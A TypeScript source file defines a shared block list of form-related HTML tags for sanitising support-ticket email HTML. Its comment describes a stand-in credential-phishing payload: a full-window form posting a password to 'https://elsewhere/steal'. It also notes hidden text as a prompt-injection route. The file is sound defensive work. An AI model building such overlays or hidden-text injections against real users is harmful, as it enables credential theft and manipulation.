/**
 * The one sanitiser setting both halves of the `bodyHtml` story must agree on.
 *
 * A ticket's HTML part is sanitised **twice**: once on write by
 * `server/src/tickets/sanitize-body-html.ts`, which stores the result in
 * `bodyHtmlSanitized`, and once at render by
 * `client/src/features/tickets/components/TicketBody.tsx`. The two passes have
 * to be configured identically, and the reason is asymmetric rather than tidy:
 *
 * - A render pass **stricter** than the write pass shows less than the column
 *   holds, with nothing saying which pass dropped what.
 * - A render pass **looser** than the write pass is worse — it is the only
 *   thing standing in front of a row that reached the database by some path the
 *   write pass never ran on (a backfill, an importer, a migration run by hand).
 *
 * Until 2026-11-22 the agreement was "both use the defaults", which needed no
 * shared file. The list below is why it needs one now.
 *
 * **Why these tags, and not an `ALLOWED_TAGS` allow-list.** DOMPurify's job is
 * to stop the HTML running code, and measured, it does: `<script>`,
 * `onerror`/`onload`, `javascript:` URLs, `<style>`, `<link>`,
 * `<meta http-equiv>`, `<base>`, `<object>`, `<embed>` and `<iframe>` — including
 * `srcdoc` — are all gone under the defaults. What the defaults keep, by design,
 * is ordinary document markup, because an email has to look like an email:
 * `<b>`, `<a href>`, `<img>`, `<table>`, `<ul>` and the `style` attribute.
 *
 * **`<form>` and `<input>` fall on the keeping side of that line, and they run
 * no code at all.** `security-reviewer` found it on 2026-11-22 and it was
 * measured through both passes: a `<form action="https://elsewhere/steal">`
 * holding `<input type="password">`, inside a
 * `style="position:fixed;inset:0;z-index:99999"` block, comes out of both
 * passes **byte-identical**. Rendered on `/tickets/:id` that is a credential
 * prompt covering the whole window, carrying the app's own URL in the address
 * bar and no cross-origin cue, built out of text the sender typed into their
 * own email. A support email has no legitimate reason to contain form UI, so
 * the fix is to refuse the tags rather than to guess an allow-list — the
 * library's own allow-list has been attacked for a decade and this project has
 * no evidence for a narrower one.
 *
 * **The list is wider than the five tags that can collect a value**, and that
 * is deliberate. `form` / `input` / `button` / `select` / `textarea` are the
 * ones that take typing; the rest take none and were measured surviving
 * anyway. Forbidding only the first five leaves the rule reading "an email may
 * not contain a form that *works*", which needs somebody to reason about which
 * tags collect. Forbidding the family leaves it reading **"an email may not
 * contain form UI"**, which is a sentence a reader can check against the list.
 * `dialog` is here for a different reason: the UA stylesheet gives
 * `<dialog open>` a border and an opaque background for free, so it imitates
 * the app's own chrome more cheaply than a `<div>`.
 *
 * **What this does not touch, so nobody reads it as more than it is.** Three
 * things survive and are recorded in the root `CLAUDE.md` Known gaps instead:
 * every remote subresource (`<img src>`/`srcset`, `<video poster>`/`src`,
 * `<audio src>`, `<source>`, `<track>`, `<svg><image href>` and `url()` inside
 * `style`) still fetches when an agent opens the ticket, which is a read
 * receipt and an IP; hidden text (`opacity:0`, `display:none`) survives, which
 * is Phase 5's prompt-injection row; and plain prose asking the reader to send
 * their password somewhere is not a sanitiser's problem at all. A CSP
 * (`form-action 'self'`, `img-src`, `media-src`) is the complete answer and
 * has nowhere to live until something serves the app's HTML document.
 *
 * Spelled as a plain `string[]` rather than a DOMPurify `Config`, so this file
 * imports nothing — `core/` may not reach for a runtime either side cannot
 * load, and a type from a library installed in both workspaces is more
 * coupling than the two call sites save.
 */
export const FORBIDDEN_BODY_HTML_TAGS = [
  // Take typing, or submit it.
  "form",
  "input",
  "button",
  "select",
  "textarea",
  // Take none, but dress the rest up as a form.
  "label",
  "fieldset",
  "legend",
  "option",
  "optgroup",
  "datalist",
  "output",
  "progress",
  // Gets a border and an opaque background from the UA stylesheet.
  "dialog",
] as const;
